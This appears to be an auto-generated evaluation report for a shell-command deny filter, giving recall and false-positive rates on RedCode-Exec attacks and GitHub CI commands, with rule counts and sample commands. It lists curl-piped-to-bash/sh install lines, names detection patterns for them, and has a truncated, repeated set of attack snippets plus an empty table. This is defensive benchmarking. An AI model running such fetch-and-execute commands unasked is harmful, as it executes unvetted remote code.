# Public-dataset evaluation (test split, rules 5228db2fe018)

591 records. dev = the tuning pool (NL2Bash, GTFOBins, Atomic Red Team); test = sources never used for tuning (RedCode-Exec, GitHub starter CI workflows). Pinned data: see bench/datasets.py.

| configuration | redcode recall | ci denied (FP) |
|---|---|---|
| default | 53 / 268 = 19.8% [15.4, 25.0] | 15 / 323 = 4.6% [2.8, 7.5] |
| strict-dynamic | 226 / 268 = 84.3% [79.5, 88.2] | 101 / 323 = 31.3% [26.5, 36.5] |

Paired, benign: strict denies 86 commands default allows, default denies 0 that strict allows (exact McNemar p = 2.58e-26).
Paired, attack: strict catches 173 more, 0 fewer (exact McNemar p = 1.67e-52).

## GTFOBins recall by function (default)

| function | recall |
|---|---|

Some GTFOBins lines are setup (`TF=$(mktemp)`) rather than the abusive step, so recall here is a lower bound on technique coverage.

## Benign commands denied by default, by rule (top 12)

| rule | count |
|---|---|
| `entropy anomaly` | 11 |
| `| sh ` | 2 |
| `cap:shellarg shell-as-argument /bin/bash` | 1 |
| `| bash ` | 1 |

## Examples of denied NL2Bash commands (default)

- `curl --silent --show-error --fail -O https://downloads.veracode.com/securityscan/pipeline-scan-LATEST.zip`  -> entropy anomaly
- `msbuild $env:Wap_Project_Path /p:Configuration=$env:Configuration /p:UapAppxPackageBuildMode=$env:Appx_Package`  -> entropy anomaly
- `Remove-Item -path $env:Wap_Project_Directory\GitHubActionsWorkflow.pfx`  -> entropy anomaly
- `gem push --KEY github --host https://rubygems.pkg.github.com/${OWNER} *.gem`  -> entropy anomaly
- `jekyll/builder:latest /bin/bash -c "chmod -R 777 /srv/jekyll && jekyll build --future"`  -> cap:shellarg shell-as-argument /bin/bash
- `mvn deploy -s $GITHUB_WORKSPACE/settings.xml`  -> entropy anomaly
- `curl -s "https://raw.githubusercontent.com/kubernetes-sigs/kustomize/master/hack/install_kustomize.sh"  | bash`  -> | bash 
- `DOCKER_TAG="$x-docker.pkg.dev/x/x:x"`  -> entropy anomaly
- `DOCKER_TAG="${GAR_LOCATION}-docker.pkg.dev/${PROJECT_ID}/${REPOSITORY}/${IMAGE}:${GITHUB_SHA}"`  -> entropy anomaly
- `curl -sfLo kustomize https://github.com/kubernetes-sigs/kustomize/releases/download/kustomize%2Fv5.4.3/kustomi`  -> entropy anomaly
- `./kustomize edit set image LOCATION-docker.pkg.dev/PROJECT_ID/REPOSITORY/IMAGE:TAG=$GAR_LOCATION-docker.pkg.de`  -> entropy anomaly
- `curl -fsSL https://clis.cloud.ibm.com/install/linux | sh`  -> | sh 

## Attack commands NOT denied (default), sample

- [redcode] `#!/bin/bash

function send_post_request {
    local url=$1
    local body=$2
    local response_status=$(curl `
- [redcode] `#!/bin/bash

function send_post_request {
    local url=$1
    local body=$2
    local response_status=$(curl `
- [redcode] `#!/bin/bash

function send_post_request {
    local url=$1
    local body=$2
    local response_status=$(curl `
- [redcode] `#!/bin/bash

function send_post_request {
    local url=$1
    local body=$2
    local response_status=$(curl `
- [redcode] `#!/bin/bash

function send_post_request {
    local url=$1
    local body=$2
    local response_status=$(curl `
- [redcode] `#!/bin/bash

function send_post_request {
    local url=$1
    local body=$2
    local response_status=$(curl `
- [redcode] `#!/bin/bash

function send_post_request {
    local url=$1
    local body=$2
    local response_status=$(curl `
- [redcode] `#!/bin/bash

function send_post_request {
    local url=$1
    local body=$2
    local response_status=$(curl `
- [redcode] `#!/bin/bash

function send_post_request {
    local url=$1
    local body=$2
    local response_status=$(curl `
- [redcode] `#!/bin/bash

function send_post_request {
    local url=$1
    local body=$2
    local response_status=$(curl `
- [redcode] `#!/bin/bash

function send_post_request {
    local url=$1
    local body=$2
    local response_status=$(curl `
- [redcode] `#!/bin/bash

function send_post_request {
    local url=$1
    local body=$2
    local response_status=$(curl `
